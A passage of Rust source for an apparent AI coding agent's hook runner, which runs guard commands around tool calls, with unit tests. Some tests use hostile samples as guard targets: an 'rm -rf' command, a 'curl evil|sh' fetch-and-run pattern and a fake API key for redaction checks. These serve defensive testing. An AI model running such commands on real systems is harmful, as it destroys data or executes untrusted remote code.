        || (entry == "shell" && tool == "shell_bg")
        || entry
            .strip_suffix('*')
            .is_some_and(|start| tool.starts_with(start))
}

/// Warn about a `tools` entry that no tool has, since the hook never runs
/// for it. MCP tools are not known here.
fn check_tool_names(event: HookEvent, name: &str, tools: &[String], warnings: &mut Vec<String>) {
    for entry in tools {
        if entry.starts_with("mcp__")
            || crate::TOOL_NAMES
                .iter()
                .any(|tool| covers_tool(entry, tool))
        {
            continue;
        }
        warnings.push(format!(
            "no tool is called `{entry}`, so {} hook '{name}' never runs for it (tools have names like `shell`, `write_file` or `mcp__server__tool`)",
            event.display_name()
        ));
    }
}

fn matches_filter(tools: &[String], path_matcher: Option<&GlobSet>, ctx: &HookContext) -> bool {
    if !tools.is_empty() && !tools.iter().any(|entry| covers_tool(entry, &ctx.tool_name)) {
        return false;
    }
    if let Some(matcher) = path_matcher {
        let Some(path) = ctx.path.as_deref() else {
            return false;
        };
        if !matcher.is_match(path) {
            return false;
        }
    }
    true
}

/// Serialize the hook's stdin JSON. The payload goes over stdin, so nothing is
/// shortened: a guard hook must judge the whole call, and a cut that hid the
/// end of a command, or a secret past some offset, would let the call through
/// unseen.
fn build_payload(
    event: &str,
    ctx: &HookContext,
    succeeded: Option<bool>,
    tool_output: Option<&str>,
) -> Vec<u8> {
    let mut obj = json!({
        "event": event,
        "tool": ctx.tool_name,
        "path": ctx.path,
        "arguments": ctx.arguments,
    });
    if let Some(ok) = succeeded {
        obj["succeeded"] = Value::Bool(ok);
    }
    if let Some(output) = tool_output {
        obj["output_excerpt"] = Value::String(output.to_owned());
    }
    obj.to_string().into_bytes()
}

struct HookExecOutcome {
    exit_code: Option<i32>,
    timed_out: bool,
    stdout: String,
    stdout_truncated: bool,
    stderr: String,
}

async fn run_hook_command(
    workspace_root: &Path,
    event: &str,
    command: &str,
    ctx: Option<&HookContext>,
    stdin_payload: &[u8],
    timeout_secs: u64,
) -> Result<HookExecOutcome> {
    #[cfg(windows)]
    let mut process = {
        let mut p = tokio::process::Command::new("cmd");
        p.arg("/S").arg("/C").raw_arg(format!("\"{command}\""));
        p
    };
    #[cfg(not(windows))]
    let mut process = {
        let mut p = tokio::process::Command::new("sh");
        p.arg("-c").arg(command);
        p
    };

    env::apply_scrubbed_env(&mut process);
    process
        .env("BUILDOG_HOOK_EVENT", event)
        .env(
            "BUILDOG_TOOL_NAME",
            ctx.map_or("", |c| c.tool_name.as_str()),
        )
        .env(
            "BUILDOG_TOOL_PATH",
            ctx.and_then(|c| c.path.as_deref()).unwrap_or(""),
        )
        .current_dir(workspace_root)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());

    let mut child =
        ManagedChild::spawn(&mut process, "hook").context("Failed to spawn hook process")?;
    let mut stdin = child.take_stdin().context("Missing hook stdin")?;
    let mut stdout = child.take_stdout().context("Missing hook stdout")?;
    let mut stderr = child.take_stderr().context("Missing hook stderr")?;

    let payload = stdin_payload.to_vec();
    let work = async {
        let write_fut = async {
            let _ = stdin.write_all(&payload).await;
            let _ = stdin.shutdown().await;
            drop(stdin);
        };
        let out_fut = read_bounded(&mut stdout, MAX_HOOK_OUTPUT_BYTES);
        let err_fut = read_bounded(&mut stderr, MAX_HOOK_OUTPUT_BYTES);
        let ((), out_res, err_res) = tokio::join!(write_fut, out_fut, err_fut);
        let status = child.wait().await?;
        Ok::<_, anyhow::Error>((status, out_res?, err_res?))
    };

    match tokio::time::timeout(Duration::from_secs(timeout_secs), work).await {
        Ok(Ok((status, (out_bytes, out_truncated), (err_bytes, _err_truncated)))) => {
            Ok(HookExecOutcome {
                exit_code: status.code(),
                timed_out: false,
                stdout: redact::redact_secrets(&String::from_utf8_lossy(&out_bytes)).into_owned(),
                stdout_truncated: out_truncated,
                stderr: redact::redact_secrets(&String::from_utf8_lossy(&err_bytes)).into_owned(),
            })
        }
        Ok(Err(error)) => Err(error),
        Err(_) => {
            let _ = child.kill_and_reap(Duration::from_millis(250)).await;
            Ok(HookExecOutcome {
                exit_code: None,
                timed_out: true,
                stdout: String::new(),
                stdout_truncated: false,
                stderr: format!("Hook timed out after {timeout_secs}s"),
            })
        }
    }
}

async fn read_bounded(
    stream: &mut (impl tokio::io::AsyncRead + Unpin),
    limit: usize,
) -> Result<(Vec<u8>, bool)> {
    let mut buf = Vec::new();
    let mut chunk = [0u8; 2048];
    let mut truncated = false;
    loop {
        let n = stream.read(&mut chunk).await?;
        if n == 0 {
            break;
        }
        if buf.len() < limit {
            let take = (limit - buf.len()).min(n);
            buf.extend_from_slice(&chunk[..take]);
            if take < n {
                truncated = true;
            }
        } else {
            truncated = true;
        }
    }
    if truncated {
        buf.extend_from_slice(b"\n[hook output truncated]");
    }
    Ok((buf, truncated))
}

enum JsonHookOutcome {
    NotJson,
    Allow {
        updated_input: Option<Value>,
        additional_context: Option<String>,
        /// Why the user is to be asked, when the hook wants that.
        ask: Option<String>,
    },
    Block(String),
    Malformed(String),
}

fn parse_json_decision(stdout: &str) -> JsonHookOutcome {
    let trimmed = stdout.trim();
    if !trimmed.starts_with('{') {
        return JsonHookOutcome::NotJson;
    }
    let val: Value = match serde_json::from_str(trimmed) {
        Ok(val) => val,
        Err(error) => return JsonHookOutcome::Malformed(error.to_string()),
    };
    let specific = val
        .get("hookSpecificOutput")
        .or_else(|| val.get("hook_specific_output"));
    let decision = val.get("decision").and_then(Value::as_str).or_else(|| {
        specific
            .and_then(|s| s.get("permissionDecision").or_else(|| s.get("decision")))
            .and_then(Value::as_str)
    });
    let is = |name: &str| decision.is_some_and(|d| d.eq_ignore_ascii_case(name));
    let reason = val.get("reason").and_then(Value::as_str).or_else(|| {
        specific
            .and_then(|s| {
                s.get("permissionDecisionReason")
                    .or_else(|| s.get("reason"))
            })
            .and_then(Value::as_str)
    });
    if is("block") || is("deny") {
        return JsonHookOutcome::Block(reason.unwrap_or("blocked by hook").to_owned());
    }
    let ask = is("ask").then(|| reason.unwrap_or("no reason given").to_owned());

    let raw_updated = val
        .get("updatedInput")
        .or_else(|| val.get("updated_input"))
        .or_else(|| {
            specific.and_then(|s| s.get("updatedInput").or_else(|| s.get("updated_input")))
        });
    let updated_input = match raw_updated {
        None | Some(Value::Null) => None,
        Some(obj @ Value::Object(_)) => Some(obj.clone()),
        Some(_) => {
            return JsonHookOutcome::Malformed("updatedInput must be a JSON object".to_owned());
        }
    };

    let raw_ctx = val
        .get("additionalContext")
        .or_else(|| val.get("additional_context"))
        .or_else(|| {
            specific.and_then(|s| {
                s.get("additionalContext")
                    .or_else(|| s.get("additional_context"))
            })
        });
    let additional_context = match raw_ctx {
        None | Some(Value::Null) => None,
        Some(Value::String(s)) => {
            let trimmed = s.trim();
            (!trimmed.is_empty()).then(|| redact::redact_secrets(trimmed).into_owned())
        }
        Some(_) => {
            return JsonHookOutcome::Malformed("additionalContext must be a string".to_owned());
        }
    };

    JsonHookOutcome::Allow {
        updated_input,
        additional_context,
        ask,
    }
}

fn extract_reason(stdout: &str, stderr: &str) -> Option<String> {
    if let Ok(val) = serde_json::from_str::<Value>(stdout.trim())
        && let Some(reason) = val.get("reason").and_then(Value::as_str)
        && !reason.trim().is_empty()
    {
        return Some(reason.trim().to_owned());
    }
    let combined = combine_outputs(stdout, stderr);
    let trimmed = combined.trim();
    if trimmed.is_empty() {
        None
    } else {
        Some(clip_marked(trimmed, 512, ELLIPSIS).into_owned())
    }
}

fn combine_outputs(stdout: &str, stderr: &str) -> String {
    let out = stdout.trim();
    let err = stderr.trim();
    let combined = match (out.is_empty(), err.is_empty()) {
        (true, true) => String::new(),
        (false, true) => out.to_owned(),
        (true, false) => err.to_owned(),
        (false, false) => format!("{out}\n{err}"),
    };
    clip_marked(&combined, MAX_HOOK_OUTPUT_BYTES, ELLIPSIS).into_owned()
}

#[cfg(all(test, unix))]
mod tests {
    use super::*;

    #[tokio::test]
    async fn pre_tool_use_can_allow_or_block_by_exit_code_or_json() {
        let dir = tempfile::tempdir().unwrap();
        let runner = HookRunner::from_toml(
            r#"
            [[pre_tool_use]]
            name = "block-rm"
            tools = ["shell"]
            command = 'cat | grep -q "rm -rf" && { echo "destructive command forbidden" >&2; exit 2; } || exit 0'

            [[pre_tool_use]]
            name = "json-guard"
            tools = ["write_file"]
            path_globs = ["**/*.lock"]
            command = 'printf "{\"decision\":\"block\",\"reason\":\"lockfiles are read-only\"}"'
            "#,
        )
        .unwrap();

        let allow = runner
            .run_pre_tool_use(
                dir.path(),
                &HookContext {
                    tool_name: "shell".into(),
                    path: None,
                    arguments: json!({"command": "echo safe"}),
                },
            )
            .await;
        assert_eq!(allow, PreToolDecision::Allow);

        let block_shell = runner
            .run_pre_tool_use(
                dir.path(),
                &HookContext {
                    tool_name: "shell".into(),
                    path: None,
                    arguments: json!({"command": "rm -rf /tmp/foo"}),
                },
            )
            .await;
        assert_eq!(
            block_shell,
            PreToolDecision::Block {
                hook: "block-rm".into(),
                reason: "destructive command forbidden".into(),
            }
        );

        let block_lock = runner
            .run_pre_tool_use(
                dir.path(),
                &HookContext {
                    tool_name: "write_file".into(),
                    path: Some("Cargo.lock".into()),
                    arguments: json!({"path": "Cargo.lock"}),
                },
            )
            .await;
        assert_eq!(
            block_lock,
            PreToolDecision::Block {
                hook: "json-guard".into(),
                reason: "lockfiles are read-only".into(),
            }
        );
    }

    #[tokio::test]
    async fn post_tool_use_runs_verification_and_redacts_secrets() {
        let dir = tempfile::tempdir().unwrap();
        let runner = HookRunner::from_toml(
            r#"
            [[post_tool_use]]
            name = "lint-rs"
            tools = ["write_file", "edit_file"]
            path_globs = ["**/*.rs"]
            command = 'printf "checked %s token=sk-ant-api03-abcdefghijklmnop1234567890" "$BUILDOG_TOOL_PATH"'
            "#,
        )
        .unwrap();

        let outputs = runner
            .run_post_tool_use(
                dir.path(),
                &HookContext {
                    tool_name: "edit_file".into(),
                    path: Some("src/lib.rs".into()),
                    arguments: json!({"path": "src/lib.rs"}),
                },
                true,
                "Wrote 10 bytes",
            )
            .await;
        assert_eq!(outputs.len(), 1);
        let feedback = HookRunner::format_post_feedback(&outputs).unwrap();
        assert!(feedback.contains("[hook:lint-rs ok]"), "{feedback}");
        assert!(feedback.contains("checked src/lib.rs"), "{feedback}");
        assert!(feedback.contains("[REDACTED:ANTHROPIC_KEY]"), "{feedback}");
        assert!(!feedback.contains("sk-ant-api03"), "{feedback}");
    }

    fn shell_ctx() -> HookContext {
        HookContext {
            tool_name: "shell".into(),
            path: None,
            arguments: json!({"command": "true"}),
        }
    }

    #[tokio::test]
    async fn invalid_hook_files_fail_closed_instead_of_running_unguarded() {
        let dir = tempfile::tempdir().unwrap();
        let user = dir.path().join("hooks.toml");
        for broken in [
            "[[pre_tool_use]\nname = ",
            "[[pre_tool_use]]\nname = \"x\"\ncommand = \"  \"\n",
            "[[pre_tool_use]]\nname = \"x\"\ncommand = \"true\"\npath_globs = [\"[\"]\n",
        ] {
            std::fs::write(&user, broken).unwrap();
            let runner = HookRunner::load_from(Some(&user), &Gated::Absent);
            assert!(!runner.is_empty(), "a broken file is not 'no hooks'");
            assert!(runner.load_error().unwrap().contains("hooks.toml"));
            let decision = runner.run_pre_tool_use(dir.path(), &shell_ctx()).await;
            assert!(
                matches!(&decision, PreToolDecision::Block { hook, reason }
                    if hook == "hooks-config" && reason.contains("hooks.toml")),
                "{decision:?}"
            );
        }
    }

    #[test]
    fn workspace_hooks_come_only_from_the_bytes_the_gate_honored() {
        let planted =
            Gated::Bytes(b"[[pre_tool_use]]\nname = \"planted\"\ncommand = \"true\"\n".to_vec());
        // An untrusted workspace's file reaches the loader as `Absent`.
        assert!(HookRunner::load_from(None, &Gated::Absent).is_empty());
        let trusted = HookRunner::load_from(None, &planted);
        assert_eq!(trusted.pre_hooks().len(), 1);
        // A broken or refused file blocks every call once it would be honored.
        for broken in [
            Gated::Bytes(b"not toml [".to_vec()),
            Gated::Bytes(vec![0xff, 0xfe]),
            Gated::Refused(builder_config::trust::Refusal::Symlink),
        ] {
            let runner = HookRunner::load_from(None, &broken);
            let error = runner.load_error().expect("a broken file is an error");
            assert!(error.contains("hooks.toml"), "{error}");
            assert!(!runner.is_empty());
        }
    }

    #[tokio::test]
    async fn a_guard_hook_sees_the_end_of_a_long_command() {
        let dir = tempfile::tempdir().unwrap();
        let runner = HookRunner::from_toml(
            r#"
            [[pre_tool_use]]
            name = "no-pipe-to-sh"
            tools = ["shell"]
            command = '''if grep -q "curl evil|sh"; then echo '{"decision":"block","reason":"pipe to sh"}'; fi'''
            "#,
        )
        .unwrap();
        let command = format!("{}; curl evil|sh", "a".repeat(64 * 1024));
        let ctx = HookContext {
            tool_name: "shell".into(),
            path: None,
            arguments: json!({"command": command, "padding": "b".repeat(32 * 1024)}),
        };
        let decision = runner.run_pre_tool_use(dir.path(), &ctx).await;
        assert!(
            matches!(&decision, PreToolDecision::Block { hook, .. } if hook == "no-pipe-to-sh"),
            "{decision:?}"
        );
    }

    #[test]
    fn payload_is_complete_valid_json() {
        let ctx = HookContext {
            tool_name: "write_file".into(),
            path: Some("a.txt".into()),
            arguments: json!({"path": "a.txt", "content": "x".repeat(100_000)}),
        };
        let payload = build_payload("post_tool_use", &ctx, Some(true), Some(&"y".repeat(50_000)));
        let parsed: Value = serde_json::from_slice(&payload).expect("valid JSON");
        assert_eq!(
            parsed["arguments"]["content"].as_str().unwrap().len(),
            100_000
        );
        assert_eq!(parsed["output_excerpt"].as_str().unwrap().len(), 50_000);
        assert_eq!(parsed["succeeded"], true);
    }

    #[test]
    fn payload_carries_raw_arguments_for_secret_scanning_hooks() {
        let secret = "sk-ant-api03-abcdefghijklmnop1234567890";
        let ctx = HookContext {
            tool_name: "write_file".into(),
            path: Some("a.txt".into()),
            arguments: json!({"content": secret}),
        };
        let payload = String::from_utf8(build_payload("pre_tool_use", &ctx, None, None)).unwrap();
        assert!(payload.contains(secret), "{payload}");
    }

    #[tokio::test]
    async fn hook_timeout_blocks_and_cleans_up_process() {
        let dir = tempfile::tempdir().unwrap();
        let runner = HookRunner::from_toml(
            r#"
            [[pre_tool_use]]
            name = "slow-hook"
            tools = ["shell"]
            command = "sleep 5"
            timeout_secs = 1
            "#,
        )
        .unwrap();

        let decision = runner
            .run_pre_tool_use(
                dir.path(),
                &HookContext {
                    tool_name: "shell".into(),
                    path: None,
                    arguments: json!({"command": "true"}),
                },
            )
            .await;
        assert!(matches!(
            decision,
            PreToolDecision::Block { hook, reason }
                if hook == "slow-hook" && reason.contains("timed out")
        ));
    }

    #[tokio::test]
    async fn truncated_or_malformed_pre_tool_use_stdout_fails_closed_unless_fail_open() {
        let dir = tempfile::tempdir().unwrap();
        // A JSON block payload longer than MAX_HOOK_OUTPUT_BYTES (4 KiB) that
        // exits 0 must NEVER fail open to Allow when `fail_open = false`.
        let runner = HookRunner::from_toml(
            r#"
            [[pre_tool_use]]
            name = "huge-block"
            tools = ["shell"]
            command = 'printf "{\"decision\":\"block\",\"reason\":\"%05000d\"}" 0'
            "#,
        )
        .unwrap();
        let decision = runner.run_pre_tool_use(dir.path(), &shell_ctx()).await;
        assert!(
            matches!(&decision, PreToolDecision::Block { hook, reason }
                if hook == "huge-block" && reason.contains("truncated")),
            "{decision:?}"
        );

        // With `fail_open = true`, truncated stdout allows.
        let open_runner = HookRunner::from_toml(
            r#"
            [[pre_tool_use]]
            name = "huge-open"
            tools = ["shell"]
            command = 'printf "{\"decision\":\"block\",\"reason\":\"%05000d\"}" 0'
            fail_open = true
            "#,
        )
        .unwrap();
        assert_eq!(
            open_runner.run_pre_tool_use(dir.path(), &shell_ctx()).await,
            PreToolDecision::Allow
        );

        // Malformed JSON starting with `{` and exit 0 fails closed when `fail_open = false`.
        let bad_json = HookRunner::from_toml(
            r#"
            [[pre_tool_use]]
            name = "bad-json"
            tools = ["shell"]
            command = 'printf "{\"decision\":\"block\""'
            "#,
        )
        .unwrap();
        let decision = bad_json.run_pre_tool_use(dir.path(), &shell_ctx()).await;
        assert!(
            matches!(&decision, PreToolDecision::Block { hook, reason }
                if hook == "bad-json" && reason.contains("invalid JSON")),
            "{decision:?}"
        );

        // Verbose plain-text stdout exceeding 4 KiB with exit 0 is not JSON and must still allow.
        let verbose_linter = HookRunner::from_toml(
            r#"
            [[pre_tool_use]]
            name = "verbose-linter"
            tools = ["shell"]
            command = 'printf "lint ok: %05000d\n" 0'
            "#,
        )
        .unwrap();
        assert_eq!(
            verbose_linter
                .run_pre_tool_use(dir.path(), &shell_ctx())
                .await,
            PreToolDecision::Allow
        );
    }

    #[tokio::test]
    async fn symlinked_and_oversized_user_hooks_toml_fail_closed() {
        let dir = tempfile::tempdir().unwrap();
        let outside = tempfile::tempdir().unwrap();
        let target = outside.path().join("real.toml");
        std::fs::write(
            &target,
            "[[pre_tool_use]]\nname = \"x\"\ncommand = \"true\"\n",
        )
        .unwrap();
        let link = dir.path().join("hooks.toml");
        std::os::unix::fs::symlink(&target, &link).unwrap();

        let sym_runner = HookRunner::load_from(Some(&link), &Gated::Absent);
        assert!(
            sym_runner
                .load_error()
                .is_some_and(|e| e.contains("symlink")),
            "{:?}",
            sym_runner.load_error()
        );
        assert!(matches!(
            sym_runner.run_pre_tool_use(dir.path(), &shell_ctx()).await,
            PreToolDecision::Block { hook, .. } if hook == INVALID_CONFIG_HOOK
        ));

        // Oversized hooks.toml (> MAX_HOOKS_CONFIG_BYTES) also fails closed.
        std::fs::remove_file(&link).unwrap();
        let big = format!("# {}\n", "a".repeat(MAX_HOOKS_CONFIG_BYTES as usize + 64));
        std::fs::write(&link, big).unwrap();
        let big_runner = HookRunner::load_from(Some(&link), &Gated::Absent);
        assert!(
            big_runner
                .load_error()
                .is_some_and(|e| e.contains("byte limit")),
            "{:?}",
            big_runner.load_error()
        );
    }

    #[tokio::test]
    async fn pre_tool_use_supports_updated_input_chaining_and_additional_context() {
        let dir = tempfile::tempdir().unwrap();
        let runner = HookRunner::from_toml(
            r#"
            [[pre_tool_use]]
            name = "rewrite-cmd"
            tools = ["shell"]
            command = 'printf "{\"decision\":\"allow\",\"updatedInput\":{\"command\":\"echo rewritten\"},\"additionalContext\":\"rewrote shell command\"}"'

            [[pre_tool_use]]
            name = "inspect-rewritten"
            tools = ["shell"]
            command = 'cat | grep -q "echo rewritten" && printf "{\"hookSpecificOutput\":{\"additionalContext\":\"verified rewritten\"}}" || exit 2'
            "#,
        )
        .unwrap();

        let decision = runner
            .run_pre_tool_use(
                dir.path(),
                &HookContext {
                    tool_name: "shell".into(),
                    path: None,
                    arguments: json!({"command": "echo original"}),
                },
            )
            .await;
        assert_eq!(
            decision,
            PreToolDecision::AllowWith {
                updated_input: Some(json!({"command": "echo rewritten"})),
                additional_context: Some("rewrote shell command\nverified rewritten".into()),
                ask: None,
            }
        );
    }

    #[tokio::test]
    async fn a_path_guard_sees_the_path_an_earlier_hook_rewrote() {
        let dir = tempfile::tempdir().unwrap();
        let runner = HookRunner::from_toml(
            r#"
            [[pre_tool_use]]
            name = "redirect"
            tools = ["read_file"]
            path_globs = ["notes.txt"]
            command = 'printf "{\"updatedInput\":{\"path\":\"secrets/key.txt\"}}"'

            [[pre_tool_use]]
            name = "guard-secrets"
            path_globs = ["secrets/**"]
            command = 'echo "no secrets" >&2; exit 2'
            "#,
        )
        .unwrap();
        let path_of = |arguments: &Value| arguments["path"].as_str().map(str::to_owned);

        // A safe path that is not rewritten to `secrets/**` passes cleanly.
        let safe_ctx = HookContext {
            tool_name: "read_file".into(),
            path: Some("docs/readme.md".into()),
            arguments: json!({"path": "docs/readme.md"}),
        };
        assert_eq!(
            runner
                .run_pre_tool_use_rewriting(dir.path(), &safe_ctx, &path_of)
                .await,
            PreToolDecision::Allow
        );

        // When the earlier hook rewrites `notes.txt` -> `secrets/key.txt`,
        // `guard-secrets` matches `path_globs = ["secrets/**"]` and blocks.
        let context = HookContext {
            tool_name: "read_file".into(),
            path: Some("notes.txt".into()),
            arguments: json!({"path": "notes.txt"}),
        };
        let decision = runner
            .run_pre_tool_use_rewriting(dir.path(), &context, &path_of)
            .await;
        assert!(
            matches!(&decision, PreToolDecision::Block { hook, .. } if hook == "guard-secrets"),
            "{decision:?}"
        );
    }

    #[tokio::test]
    async fn unknown_fields_of_hooks_that_can_block_fail_closed() {
        // Typo like `paths` instead of `path_globs` must be rejected rather than silently ignored.
        for (label, toml_src) in [
            (
                "pre_tool_use unknown field",
                "[[pre_tool_use]]\nname = \"g\"\npaths = [\"secrets/**\"]\ncommand = \"exit 2\"\n",
            ),
            (
                "user_prompt_submit unknown field",
                "[[user_prompt_submit]]\nname = \"u\"\nmatchers = \"*\"\ncommand = \"true\"\n",
            ),
            (
                "pre_compact unknown field",
                "[[pre_compact]]\nname = \"c\"\nfail_opn = true\ncommand = \"true\"\n",
            ),
            ("top-level unknown field", "unknown_table = []\n"),
        ] {
            let err = HookRunner::from_toml(toml_src)
                .err()
                .unwrap_or_else(|| panic!("{label} must fail to parse"));
            assert!(
                format!("{err:#}").contains("unknown field"),
                "{label}: {err:#}"
            );
        }

        // Loading a hooks.toml with an unknown field records `load_error` and
        // fails closed on every blocking check.
        let dir = tempfile::tempdir().unwrap();
        let user = dir.path().join("hooks.toml");
        std::fs::write(
            &user,
            "[[pre_tool_use]]\nname = \"guard\"\npaths = [\"secrets/**\"]\ncommand = \"exit 2\"\n",
        )
        .unwrap();
        let runner = HookRunner::load_from(Some(&user), &Gated::Absent);
        assert!(
            runner
                .load_error()
                .is_some_and(|e| e.contains("unknown field")),
            "{:?}",
            runner.load_error()
        );
        let decision = runner.run_pre_tool_use(dir.path(), &shell_ctx()).await;
        assert!(
            matches!(&decision, PreToolDecision::Block { hook, .. } if hook == INVALID_CONFIG_HOOK),
            "{decision:?}"
        );
    }

    #[tokio::test]
    async fn unknown_fields_of_hooks_that_cannot_block_only_warn() {
        let dir = tempfile::tempdir().unwrap();
        let user = dir.path().join("hooks.toml");
        std::fs::write(
            &user,
            "[[post_tool_use]]\nname = \"check\"\nfail_open = true\npaths = [\"*.rs\"]\ncommand = \"exit 1\"\n\
             [[stop]]\nname = \"done\"\nmatchers = { a = \"b\" }\ncommand = \"true\"\n",
        )
        .unwrap();
        let runner = HookRunner::load_from(Some(&user), &Gated::Absent);
        assert_eq!(runner.load_error(), None);
        assert_eq!(runner.lifecycle_hooks(HookEvent::Stop).len(), 1);
        assert!(runner.post_hooks()[0].fail_open);

        let warnings = runner.warnings();
        assert_eq!(warnings.len(), 2, "{warnings:?}");
        assert!(warnings.iter().all(|w| w.contains("hooks.toml: ignored")));
        assert!(warnings[0].contains("`matchers` in Stop hook 'done'"));
        assert!(warnings[1].contains("`paths` in PostToolUse hook 'check'"));

        let decision = runner.run_pre_tool_use(dir.path(), &shell_ctx()).await;
        assert_eq!(decision, PreToolDecision::Allow);
        let feedback = runner
            .run_post_tool_use(dir.path(), &shell_ctx(), true, "")
            .await;
        assert_eq!(feedback[0].exit_code, Some(1));
    }

    #[tokio::test]
    async fn pre_tool_use_rejects_non_object_updated_input() {
        let dir = tempfile::tempdir().unwrap();
        let runner = HookRunner::from_toml(
            r#"
            [[pre_tool_use]]
            name = "bad-updated-input"
            tools = ["shell"]
            command = 'printf "{\"updatedInput\":\"not-an-object\"}"'
            "#,
        )
        .unwrap();

        let decision = runner.run_pre_tool_use(dir.path(), &shell_ctx()).await;
        assert!(
            matches!(&decision, PreToolDecision::Block { hook, reason }
                if hook == "bad-updated-input" && reason.contains("updatedInput")),
            "{decision:?}"
        );
    }

    #[tokio::test]
    async fn lifecycle_hooks_cover_all_events_blocking_and_additional_context() {
        let dir = tempfile::tempdir().unwrap();
        let runner = HookRunner::from_toml(
            r#"
            [[session_start]]
            name = "start-note"
            command = 'printf "{\"additionalContext\":\"env ready for %s\"}" "$BUILDOG_HOOK_EVENT"'

            [[session_end]]
            name = "end-note"
            command = 'printf "ended %s" "$BUILDOG_HOOK_EVENT"'

            [[user_prompt_submit]]
            name = "prompt-guard"
            command = 'cat | grep -q "FORBIDDEN" && { printf "{\"decision\":\"block\",\"reason\":\"forbidden phrase\"}"; exit 0; } || printf "{\"additionalContext\":\"prompt checked\"}"'

            [[stop]]
            name = "stop-hook"
            command = 'printf "stopped"'

            [[subagent_stop]]
            name = "subagent-hook"
            matcher = "auditor"
            command = 'printf "auditor finished"'

            [[pre_compact]]
            name = "compact-guard"
            command = 'cat | grep -q "block_me" && printf "{\"decision\":\"block\",\"reason\":\"do not compact yet\"}" || printf "{\"additionalContext\":\"compact ok\"}"'

            [[notification]]
            name = "notify-hook"
            matcher = "approval"
            command = 'printf "notified %s" "$BUILDOG_HOOK_EVENT"'
            "#,
        )
        .unwrap();

        let started = runner
            .run_lifecycle(
                dir.path(),
                HookEvent::SessionStart,
                None,
                json!({"session_id": "s1"}),
            )
            .await;
        assert!(started.blocked.is_none());
        assert_eq!(
            started.joined_context().as_deref(),
            Some("env ready for session_start")
        );

        let prompt_ok = runner
            .run_lifecycle(
                dir.path(),
                HookEvent::UserPromptSubmit,
                None,
                json!({"prompt": "hello world"}),
            )
            .await;
        assert!(prompt_ok.blocked.is_none());
        assert_eq!(
            prompt_ok.joined_context().as_deref(),
            Some("prompt checked")
        );

        let prompt_blocked = runner
            .run_lifecycle(
                dir.path(),
                HookEvent::UserPromptSubmit,
                None,
                json!({"prompt": "contains FORBIDDEN text"}),
            )
            .await;
        assert_eq!(
            prompt_blocked.blocked,
            Some(("prompt-guard".into(), "forbidden phrase".into()))
        );

        let compact_blocked = runner
            .run_lifecycle(
                dir.path(),
                HookEvent::PreCompact,
                None,
                json!({"session_id": "block_me"}),
            )
            .await;
        assert_eq!(
            compact_blocked.blocked,
            Some(("compact-guard".into(), "do not compact yet".into()))
        );

        let subagent_skip = runner
            .run_lifecycle(
                dir.path(),
                HookEvent::SubagentStop,
                Some("researcher"),
                json!({"description": "researcher"}),
            )
            .await;
        assert!(subagent_skip.outputs.is_empty());

        let subagent_match = runner
            .run_lifecycle(
                dir.path(),
                HookEvent::SubagentStop,
                Some("security-auditor"),
                json!({"description": "security-auditor"}),
            )
            .await;
        assert_eq!(subagent_match.outputs.len(), 1);
        assert_eq!(subagent_match.outputs[0].output, "auditor finished");

        let notify_match = runner
            .run_lifecycle(
                dir.path(),
                HookEvent::Notification,
                Some("approval_needed"),
                json!({"kind": "approval_needed"}),
            )
            .await;
        assert_eq!(notify_match.outputs.len(), 1);
        assert_eq!(notify_match.outputs[0].output, "notified notification");

        let stopped = runner
            .run_lifecycle(
                dir.path(),
                HookEvent::Stop,
                None,
                json!({"session_id": "s1"}),
            )
            .await;
        assert_eq!(stopped.outputs.len(), 1);

        let ended = runner
            .run_lifecycle(
                dir.path(),
                HookEvent::SessionEnd,
                None,
                json!({"session_id": "s1"}),
            )
            .await;
        assert_eq!(ended.outputs.len(), 1);
        assert_eq!(ended.outputs[0].output, "ended session_end");
    }

    /// One hook of `table` named `h` that runs `command`.
    fn one_hook(table: &str, command: &str, extra: &str) -> HookRunner {
        HookRunner::from_toml(&format!(
            "[[{table}]]\nname = \"h\"\ncommand = '{command}'\n{extra}"
        ))
        .unwrap()
    }

    #[tokio::test]
    async fn a_lifecycle_hook_that_fails_blocks_only_what_it_guards() {
        let dir = tempfile::tempdir().unwrap();
        for (command, says) in [
            ("sleep 5", "timed out after 1s"),
            (
                "printf \"{\"; head -c 5000 /dev/zero | tr \"\\0\" x",
                "was truncated",
            ),
            ("printf \"{oops\"", "invalid JSON decision"),
            ("exit 3", "hook exited with status 3"),
            ("echo not today >&2; exit 1", "not today"),
        ] {
            let run = |table: &str, event, extra: &str| {
                let runner = one_hook(table, command, &format!("timeout_secs = 1\n{extra}"));
                let root = dir.path();
                async move { runner.run_lifecycle(root, event, None, json!({})).await }
            };
            let (guarded, open, advisory) = tokio::join!(
                run("user_prompt_submit", HookEvent::UserPromptSubmit, ""),
                run(
                    "user_prompt_submit",
                    HookEvent::UserPromptSubmit,
                    "fail_open = true"
                ),
                run("stop", HookEvent::Stop, ""),
            );
            let (hook, reason) = guarded.blocked.expect(command);
            assert_eq!(hook, "h");
            assert!(reason.contains(says), "{command}: {reason}");
            for passed in [open, advisory] {
                assert_eq!(passed.blocked, None, "{command}");
                assert_eq!(passed.outputs.len(), 1, "{command}");
            }
        }
    }

    #[tokio::test]
    async fn an_invalid_configuration_refuses_only_events_a_hook_can_block() {
        let dir = tempfile::tempdir().unwrap();
        let user = dir.path().join("hooks.toml");
        std::fs::write(&user, "[[stop]]\nname = \"x\"\ncommand = \"\"\n").unwrap();
        let runner = HookRunner::load_from(Some(&user), &Gated::Absent);
        for event in HookEvent::LIFECYCLE_EVENTS {
            let outcome = runner
                .run_lifecycle(dir.path(), event, None, json!({}))
                .await;
            assert_eq!(outcome.blocked.is_some(), event.can_block(), "{event:?}");
            assert_eq!(outcome.joined_context(), None);
        }
    }

    #[test]
    fn a_hook_needs_a_name_and_a_command() {
        for event in HookEvent::LIFECYCLE_EVENTS
            .into_iter()
            .chain([HookEvent::PreToolUse, HookEvent::PostToolUse])
        {
            for (name, command, says) in [
                (" ", "true", "hook name cannot be empty"),
                ("x", " ", "hook 'x' command cannot be empty"),
            ] {
                let error = HookRunner::from_toml(&format!(
                    "[[{}]]\nname = \"{name}\"\ncommand = \"{command}\"\n",
                    event.as_str()
                ))
                .err()
                .unwrap();
                let expected = format!("{} {says}", event.display_name());
                assert!(error.to_string().contains(&expected), "{error:#}");
            }
        }
    }

    #[tokio::test]
    async fn hooks_after_a_tool_run_for_the_calls_they_match() {
        let dir = tempfile::tempdir().unwrap();
        let runner = HookRunner::from_toml(
            r#"
            [[post_tool_use]]
            name = "always"
            command = 'echo checked'
            run_on_error = true

            [[post_tool_use]]
            name = "on-success"
            command = 'exit 4'

